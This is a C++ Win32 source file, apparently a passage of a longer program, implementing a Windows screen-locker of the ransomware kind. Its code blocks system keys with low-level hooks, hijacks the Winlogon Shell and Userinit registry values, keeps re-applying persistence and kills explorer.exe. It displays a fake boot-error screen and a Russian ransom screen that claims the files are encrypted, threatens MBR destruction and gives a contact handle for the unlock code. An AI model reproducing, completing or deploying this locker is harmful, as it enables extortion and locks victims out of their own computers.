    std::wstring stored = RegGetStr(HKEY_LOCAL_MACHINE, REG_ROOT, L"Hash", L"");
    if (stored.empty()) return;
    std::wstring cur = ComputeFileHash();
    if (!cur.empty() && cur != stored)
    {
        std::wstring orig = g_ExePath + L".orig";
        if (GetFileAttributesW(orig.c_str()) != INVALID_FILE_ATTRIBUTES)
        {
            CopyFileW(orig.c_str(), g_ExePath.c_str(), FALSE);
            Log(L"integrity: restored from .orig");
        }
    }
}

// ============================================================
// GLOBALS
// ============================================================
static HHOOK g_hKeyHook = nullptr;
static HHOOK g_hMouseHook = nullptr;
static HWND  g_hLocker = nullptr;
static HWND  g_hEdit = nullptr;
static HWND  g_hWarning = nullptr;
static HBRUSH g_hBlack = nullptr;
static HBRUSH g_hBlue = nullptr;
static HBRUSH g_hDarkRed = nullptr;
static HBRUSH g_hWhite = nullptr;
static HFONT g_hConsolasBig = nullptr;
static HFONT g_hConsolasMid = nullptr;
static HFONT g_hConsolasSmall = nullptr;
static HFONT g_hConsolasHuge = nullptr;
static HFONT g_hConsolasTiny = nullptr;
static std::wstring g_LoadingScript;
static int  g_LoadingPos = 0;
static int  g_LoadingPct = 0;
static bool g_LoadingDone = false;

static const int TIMER_TYPE_CHAR = 1;
static const int TIMER_PROGRESS = 2;
static const int TIMER_WARN_CLOSE = 4;
static const int TIMER_RED_FRAME = 5;
static const int TIMER_HEAL = 6;

// ============================================================
// HOOKS
// ============================================================
static void ShowWarningInternal();

static LRESULT CALLBACK LowLevelKeyboard(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        bool down = (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN);
        if (down)
        {
            bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
            bool alt = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
            bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
            DWORD vk = k->vkCode;
            bool block =
                (alt && vk == VK_F4) || (alt && vk == VK_TAB) || (alt && vk == VK_ESCAPE) ||
                (alt && vk == VK_SPACE) ||
                (ctrl && vk == VK_ESCAPE) ||
                (ctrl && shift && vk == VK_ESCAPE) ||
                (vk == VK_LWIN) || (vk == VK_RWIN);
            if (block)
            {
                BypassLog(L"key %lu", vk);
                ShowWarningInternal();
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
}

static LRESULT CALLBACK LowLevelMouse(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP)
            return 1;
    }
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

static void InstallHooks()
{
    g_hKeyHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboard, GetModuleHandleW(nullptr), 0);
    g_hMouseHook = SetWindowsHookExW(WH_MOUSE_LL, LowLevelMouse, GetModuleHandleW(nullptr), 0);
}

static void RemoveHooks()
{
    if (g_hKeyHook) { UnhookWindowsHookEx(g_hKeyHook); g_hKeyHook = nullptr; }
    if (g_hMouseHook) { UnhookWindowsHookEx(g_hMouseHook); g_hMouseHook = nullptr; }
}

// ============================================================
// WARNING WINDOW
// ============================================================
static LRESULT CALLBACK WarningProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hDarkRed);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 255, 255));
        SelectObject(hdc, g_hConsolasMid);
        DrawTextW(hdc, L"ОБНАРУЖЕНА ПОПЫТКА ОБХОДА СИСТЕМЫ!",
            -1, &rc, DT_CENTER | DT_VCENTER | DT_WORDBREAK);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_KEYDOWN:
    case WM_LBUTTONDOWN:
        KillTimer(hWnd, TIMER_WARN_CLOSE);
        DestroyWindow(hWnd);
        return 0;
    case WM_TIMER:
        if (wParam == TIMER_WARN_CLOSE)
        {
            KillTimer(hWnd, TIMER_WARN_CLOSE);
            DestroyWindow(hWnd);
        }
        return 0;
    case WM_DESTROY:
        g_hWarning = nullptr;
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void ShowWarningInternal()
{
    if (g_hWarning && IsWindow(g_hWarning)) return;
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int w = 280, h = 130;
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaWarn", L"",
        WS_POPUP | WS_VISIBLE,
        (sw - w) / 2, (sh - h) / 2, w, h,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;
    g_hWarning = hwnd;
    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    SetTimer(hwnd, TIMER_WARN_CLOSE, 3000, nullptr);
    SetForegroundWindow(hwnd);
}

// ============================================================
// LOADING (чёрный экран с красным текстом и «черепом»)
// ============================================================
static void DrawSkull(HDC hdc, int cx, int cy, int scale)
{
    // окно Windows
    HPEN pen = CreatePen(PS_SOLID, 2, RGB(200, 200, 255));
    HGDIOBJ oldPen = SelectObject(hdc, pen);
    HGDIOBJ oldBrush = SelectObject(hdc, GetStockObject(NULL_BRUSH));
    Rectangle(hdc, cx - 8 * scale, cy - 10 * scale, cx + 8 * scale, cy - 2 * scale);
    MoveToEx(hdc, cx, cy - 10 * scale, nullptr);
    LineTo(hdc, cx, cy - 2 * scale);
    MoveToEx(hdc, cx - 8 * scale, cy - 6 * scale, nullptr);
    LineTo(hdc, cx + 8 * scale, cy - 6 * scale);

    // кости (X)
    for (int dir = -1; dir <= 1; dir += 2)
    {
        MoveToEx(hdc, cx - 14 * scale, cy + 4 * scale, nullptr);
        LineTo(hdc, cx + 14 * scale, cy + (dir > 0 ? 14 : 14) * scale);
        // простая крестовина
    }
    MoveToEx(hdc, cx - 12 * scale, cy + 16 * scale, nullptr);
    LineTo(hdc, cx + 12 * scale, cy + 4 * scale);
    MoveToEx(hdc, cx - 12 * scale, cy + 4 * scale, nullptr);
    LineTo(hdc, cx + 12 * scale, cy + 16 * scale);

    SelectObject(hdc, oldPen);
    SelectObject(hdc, oldBrush);
    DeleteObject(pen);
}

static LRESULT CALLBACK LoadingProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        SetTimer(hWnd, TIMER_TYPE_CHAR, 30, nullptr);
        SetTimer(hWnd, TIMER_PROGRESS, 80, nullptr);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hBlack);
        SetBkMode(hdc, TRANSPARENT);

        int w = rc.right, h = rc.bottom;

        // красные boot error строки сверху
        SetTextColor(hdc, RGB(255, 40, 40));
        SelectObject(hdc, g_hConsolasMid);
        RECT tr = rc; tr.left = 40; tr.top = 30; tr.right = w - 40;
        std::wstring shown = g_LoadingScript.substr(0, g_LoadingPos);
        DrawTextW(hdc, shown.c_str(), -1, &tr, DT_LEFT | DT_TOP | DT_NOCLIP);

        // логотип по центру
        DrawSkull(hdc, w / 2, h / 2 + 60, 4);

        // процент
        SetTextColor(hdc, RGB(200, 200, 200));
        SelectObject(hdc, g_hConsolasBig);
        wchar_t pct[32]; swprintf(pct, 32, L"%d%%", g_LoadingPct);
        RECT pr = rc; pr.top = h - 80;
        DrawTextW(hdc, pct, -1, &pr, DT_CENTER | DT_TOP);

        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_TIMER:
        if (wParam == TIMER_TYPE_CHAR)
        {
            if (g_LoadingPos < (int)g_LoadingScript.size()) g_LoadingPos++;
            else KillTimer(hWnd, TIMER_TYPE_CHAR);
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        else if (wParam == TIMER_PROGRESS)
        {
            static int tick = 0;
            tick++;
            if (tick < 50) { g_LoadingPct += rand() % 4; if (g_LoadingPct > 99) g_LoadingPct = 99; }
            else g_LoadingPct = 100;
            InvalidateRect(hWnd, nullptr, FALSE);
            if (g_LoadingPct >= 100 && !g_LoadingDone)
            {
                g_LoadingDone = true;
                KillTimer(hWnd, TIMER_PROGRESS);
                DestroyWindow(hWnd);
            }
        }
        return 0;
    case WM_DESTROY:
        KillTimer(hWnd, TIMER_TYPE_CHAR);
        KillTimer(hWnd, TIMER_PROGRESS);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLoading(HWND* outHwnd)
{
    g_LoadingScript =
        L"Booting Windows .....\r\n"
        L"Boot error: 0x03527737\r\n"
        L"Boot error: 0x0266712\r\n"
        L"Boot error: 0x02897593\r\n"
        L"Boot error: 0x01447812\r\n"
        L"Boot error: 0x0150974\r\n"
        L"Boot error: 0x03873700\r\n"
        L"Boot error: 0x0700882\r\n"
        L"Boot error: 0x03803618\r\n"
        L"Memory section at address 0x0424* is locked!\r\n"
        L"Service KillerCryptor started.\r\n"
        L"\r\n"
        L"* Windows blocked!\r\n";
    g_LoadingPos = 0;
    g_LoadingPct = 0;
    g_LoadingDone = false;

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaLoad", L"",
        WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    *outHwnd = hwnd;
    if (hwnd)
    {
        ShowWindow(hwnd, SW_MAXIMIZE);
        SetForegroundWindow(hwnd);
    }
}

// ============================================================
// LOCKER WINDOW
// ============================================================
static void DoRecovery();
static LRESULT CALLBACK EditSubclassProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam,
    UINT_PTR uIdSubclass, DWORD_PTR dwRefData);

static void CheckPassword(HWND hWnd)
{
    wchar_t buf[256]; GetWindowTextW(g_hEdit, buf, 256);
    if (wcscmp(buf, UNLOCK_PASSWORD) == 0)
    {
        g_Recovering = true;
        RemoveHooks();
        DoRecovery();
        DestroyWindow(hWnd);
    }
    else
    {
        SetWindowTextW(g_hEdit, L"");
        g_Attempts++;
        InvalidateRect(hWnd, nullptr, FALSE);
        SetTimer(hWnd, TIMER_RED_FRAME, 500, nullptr);
        BypassLog(L"wrong password, attempt %d", g_Attempts);
    }
}

static void LayoutLocker(HWND hWnd)
{
    if (!g_hEdit) return;
    RECT rc; GetClientRect(hWnd, &rc);
    int cw = rc.right - rc.left;
    int ch = rc.bottom - rc.top;
    int editW = 700;
    int editH = 40;
    int ex = (cw - editW) / 2;
    int ey = ch / 2 + 40;
    MoveWindow(g_hEdit, ex, ey, editW, editH, TRUE);
}

static void DrawLockerLayout(HDC hdc, HWND hWnd)
{
    RECT rc; GetClientRect(hWnd, &rc);
    FillRect(hdc, &rc, g_hBlue);
    SetBkMode(hdc, TRANSPARENT);

    int cw = rc.right, ch = rc.bottom;

    // layout
    int boxW = 900;
    int boxX = (cw - boxW) / 2;
    int boxY = ch / 2 - 200;

    // "Ваши файлы зашифрованы" — белый фон, чёрный текст
    RECT titleBox = { boxX + 200, boxY, boxX + boxW - 200, boxY + 40 };
    FillRect(hdc, &titleBox, g_hWhite);
    SetTextColor(hdc, RGB(0, 0, 0));
    SelectObject(hdc, g_hConsolasSmall);
    DrawTextW(hdc, L"Ваши файлы зашифрованы", -1, &titleBox,
        DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    // описание — белая рамка, белый текст
    RECT descBox = { boxX, boxY + 50, boxX + boxW, boxY + 280 };
    HPEN pen = CreatePen(PS_SOLID, 2, RGB(255, 255, 255));
    HGDIOBJ oldPen = SelectObject(hdc, pen);
    HGDIOBJ oldBrush = SelectObject(hdc, GetStockObject(NULL_BRUSH));
    Rectangle(hdc, descBox.left, descBox.top, descBox.right, descBox.bottom);
    SelectObject(hdc, oldPen); SelectObject(hdc, oldBrush);
    DeleteObject(pen);

    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    RECT descText = { descBox.left + 15, descBox.top + 15, descBox.right - 15, descBox.bottom - 15 };
    DrawTextW(hdc,
        L"Упс! Вы подверглись масштабной хакерской атаке и теперь ваш компьютер\r\n"
        L"заблокирован, а все файлы на нём зашифрованы хакерской группировкой\r\n"
        L"DbtTraceKit. Любые действия, связанные с попыткой обмануть систему нанесут\r\n"
        L"непоправимый вред Вашему компьютеру и приведут к потере важной\r\n"
        L"информации без возможности восстановления. При попытке снять блокировку\r\n"
        L"MBR (главный загрузчик материнской платы) будет снесён, а все компоненты\r\n"
        L"компьютера сожжены рекурсивной нагрузкой.\r\n\r\n"
        L"                Для разблокировки свяжитесь с   @JleHuH",
        -1, &descText, DT_LEFT | DT_TOP | DT_WORDBREAK);

    // поле ввода — белый фон, чёрный текст (уже EDIT), рамка
    RECT editBox = { boxX + 15, boxY + 300, boxX + boxW - 15, boxY + 340 };
    Rectangle(hdc, editBox.left, editBox.top, editBox.right, editBox.bottom);

    // подпись над полем
    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    RECT label = { boxX + 15, boxY + 270, boxX + boxW - 15, boxY + 300 };
    DrawTextW(hdc, L"Введите код разблокировки:", -1, &label,
        DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    // подсказка Enter справа
    RECT enterBox = { boxX + boxW - 150, boxY + 345, boxX + boxW - 15, boxY + 375 };
    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    DrawTextW(hdc, L"Enter [Ввод]", -1, &enterBox,
        DT_RIGHT | DT_VCENTER | DT_SINGLELINE);

    // левый нижний — Current PC
    wchar_t comp[256]; DWORD csz = 256;
    GetComputerNameW(comp, &csz);
    wchar_t pcLine[512];
    swprintf(pcLine, 512, L"Current PC: %s", comp);
    RECT pcBox = { boxX, boxY + 345, boxX + 400, boxY + 375 };
    DrawTextW(hdc, pcLine, -1, &pcBox, DT_LEFT | DT_VCENTER | DT_SINGLELINE);

    // ID в самом низу
    wchar_t idLine[256];
    swprintf(idLine, 256, L"ID: %s", g_PcId.c_str());
    RECT idBox = { 30, ch - 40, cw - 30, ch - 10 };
    SetTextColor(hdc, RGB(200, 200, 200));
    DrawTextW(hdc, idLine, -1, &idBox, DT_LEFT | DT_BOTTOM | DT_SINGLELINE);
}

static LRESULT CALLBACK LockerProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        g_hLocker = hWnd;
        SetTimer(hWnd, TIMER_HEAL, 4000, nullptr);
        return 0;
    case WM_SIZE:
        LayoutLocker(hWnd);
        InvalidateRect(hWnd, nullptr, FALSE);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        DrawLockerLayout(hdc, hWnd);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_CTLCOLOREDIT:
    {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(0, 0, 0));
        SetBkColor(hdc, RGB(255, 255, 255));
        return (LRESULT)g_hWhite;
    }
    case WM_TIMER:
        if (wParam == TIMER_RED_FRAME)
        {
            KillTimer(hWnd, TIMER_RED_FRAME);
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        else if (wParam == TIMER_HEAL)
        {
            const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
            std::wstring shell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"");
            if (_wcsicmp(shell.c_str(), g_ExePath.c_str()) != 0)
                RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", g_ExePath);
            std::wstring ui = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"");
            if (ui.find(g_ExePath) == std::wstring::npos)
            {
                std::wstring nu = g_ExePath + L",C:\\Windows\\system32\\userinit.exe,";
                RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", nu);
            }
            EnsurePersistence();
            KillProcessesByName(L"explorer.exe");
            VerifyIntegrity();
            if (GetForegroundWindow() != hWnd)
            {
                SetForegroundWindow(hWnd);
                SetWindowPos(hWnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
            }
        }
        return 0;
    case WM_CLOSE:
        if (!g_Recovering) return 0;
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLocker()
{
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaLocker", L"",
        WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;

    g_hLocker = hwnd;
    ShowWindow(hwnd, SW_MAXIMIZE);
    SetForegroundWindow(hwnd);

    g_hEdit = CreateWindowExW(
        0, L"EDIT", L"",
        WS_CHILD | WS_VISIBLE | ES_CENTER | ES_AUTOHSCROLL,
        0, 0, 700, 40, hwnd, (HMENU)1001, GetModuleHandleW(nullptr), nullptr);
    SendMessageW(g_hEdit, WM_SETFONT, (WPARAM)g_hConsolasMid, TRUE);
    SendMessageW(g_hEdit, EM_SETLIMITTEXT, 256, 0);

    LayoutLocker(hwnd);
    SetWindowSubclass(g_hEdit, EditSubclassProc, 1, 0);
    SetFocus(g_hEdit);
    InvalidateRect(hwnd, nullptr, TRUE);
}

// ============================================================
// EDIT SUBCLASS
// ============================================================
static LRESULT CALLBACK EditSubclassProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam,
    UINT_PTR uIdSubclass, DWORD_PTR dwRefData)
{
    if (msg == WM_KEYDOWN && wParam == VK_RETURN)
    {
        CheckPassword(g_hLocker);
        return 0;
    }
    if (msg == WM_PASTE || msg == WM_COPY || msg == WM_CUT)
        return 0;
    if (msg == WM_CHAR || msg == WM_KEYUP)
    {
        LRESULT r = DefSubclassProc(hWnd, msg, wParam, lParam);
        if (g_hLocker) InvalidateRect(g_hLocker, nullptr, FALSE);
        return r;
    }
    return DefSubclassProc(hWnd, msg, wParam, lParam);
}

// ============================================================
// RECOVERY
// ============================================================
static void DoRecovery()
{
    Log(L"recovery start");
    RestoreWinlogon();
    ScStopAndDelete();

    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONLOGON);
    RunHidden(cmd);
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONSTART);
    RunHidden(cmd);
    RegDeleteValueSafe(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", SVC_NAME);

    RestoreIfeo();
    RestorePolicies();
    RestoreAcl();
    RestoreNetworkBlock();
    RestoreHardening();
    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_ROOT);

    if (!g_InstallDir.empty())
    {
        std::wstring exeCopy = g_ExePath;
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        std::wstring bat = std::wstring(tmp) + L"vanta_cleanup.bat";
        HANDLE h = CreateFileW(bat.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE)
        {
            wchar_t body[1024];
            swprintf(body, 1024,
                L"@echo off\r\n"
                L"timeout /t 2 /nobreak >nul\r\n"
                L"del /f /q \"%ls\"\r\n"
                L"rmdir /s /q \"%ls\"\r\n"
                L"del /f /q \"%%~f0\"\r\n",
                exeCopy.c_str(), g_InstallDir.c_str());
            DWORD wr = 0;
            WriteFile(h, body, (DWORD)(wcslen(body) * sizeof(wchar_t)), &wr, nullptr);
            CloseHandle(h);
            RunHidden(bat);
        }
    }
    ShellExecuteW(nullptr, L"open", L"explorer.exe", nullptr, nullptr, SW_SHOWNORMAL);
    Log(L"recovery done");
}

// ============================================================
// ENTRY
// ============================================================
static void InitPaths()
{
    wchar_t exe[MAX_PATH]; GetModuleFileNameW(nullptr, exe, MAX_PATH);
    std::wstring currentExe = exe;
    if (currentExe.find(L"\\ProgramData\\Microsoft\\") != std::wstring::npos)
    {
        std::wstring dir = currentExe;
        size_t pos = dir.find_last_of(L'\\');
        if (pos != std::wstring::npos) dir = dir.substr(0, pos);
        g_InstallDir = dir;
        g_ExePath = currentExe;
    }
    else
    {
        g_InstallDir = GetProgramDataDir() + L"\\Microsoft\\" + RandomName();
        g_ExePath = g_InstallDir + L"\\svc.exe";
    }
    g_LogPath = g_InstallDir + L"\\log.txt";
    g_BypassLog = g_InstallDir + L"\\bypass.log";
    g_PcId = MakePcId();
}

static void RegisterClasses()
{
    WNDCLASSEXW wc = { sizeof(wc) };
    wc.lpfnWndProc = LoadingProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = g_hBlack;
    wc.lpszClassName = L"VantaLoad";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = LockerProc;
    wc.hbrBackground = g_hBlue;
    wc.lpszClassName = L"VantaLocker";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = WarningProc;
    wc.hbrBackground = g_hDarkRed;
    wc.lpszClassName = L"VantaWarn";
    RegisterClassExW(&wc);
}

static void CreateFonts()
{
    g_hConsolasBig = CreateFontW(-32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasMid = CreateFontW(-22, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasSmall = CreateFontW(-18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasHuge = CreateFontW(-48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasTiny = CreateFontW(-14, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE, PWSTR, int)
{
    srand((unsigned)GetTickCount64());
    g_hBlack = CreateSolidBrush(RGB(0, 0, 0));
    g_hBlue = CreateSolidBrush(RGB(0, 20, 110));
    g_hDarkRed = CreateSolidBrush(RGB(120, 0, 0));
    g_hWhite = CreateSolidBrush(RGB(255, 255, 255));

    InitPaths();
    EnsureDir(g_InstallDir);
    Log(L"start %s", g_ExePath.c_str());
    VerifyIntegrity();
    InstallSelf();
    SaveHash();

    InstallPersistence();
    DisableOtherAdmins();
    ApplyNetworkBlock();
    ApplyHardening();
    ReplaceWinlogon();
    ApplyPolicies();
    ApplyAcl();
    ApplyIfeo();

    CreateFonts();
    RegisterClasses();
    InstallHooks();

    KillProcessesByName(L"explorer.exe");
    RunHidden(L"taskkill /F /IM explorer.exe");

    HWND hLoading = nullptr;
    RunLoading(&hLoading);

    MSG msg;
    while (hLoading && IsWindow(hLoading))
    {
        if (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(10);
    }

    RunLocker();

    while (GetMessageW(&msg, nullptr, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    RemoveHooks();
    return 0;
}
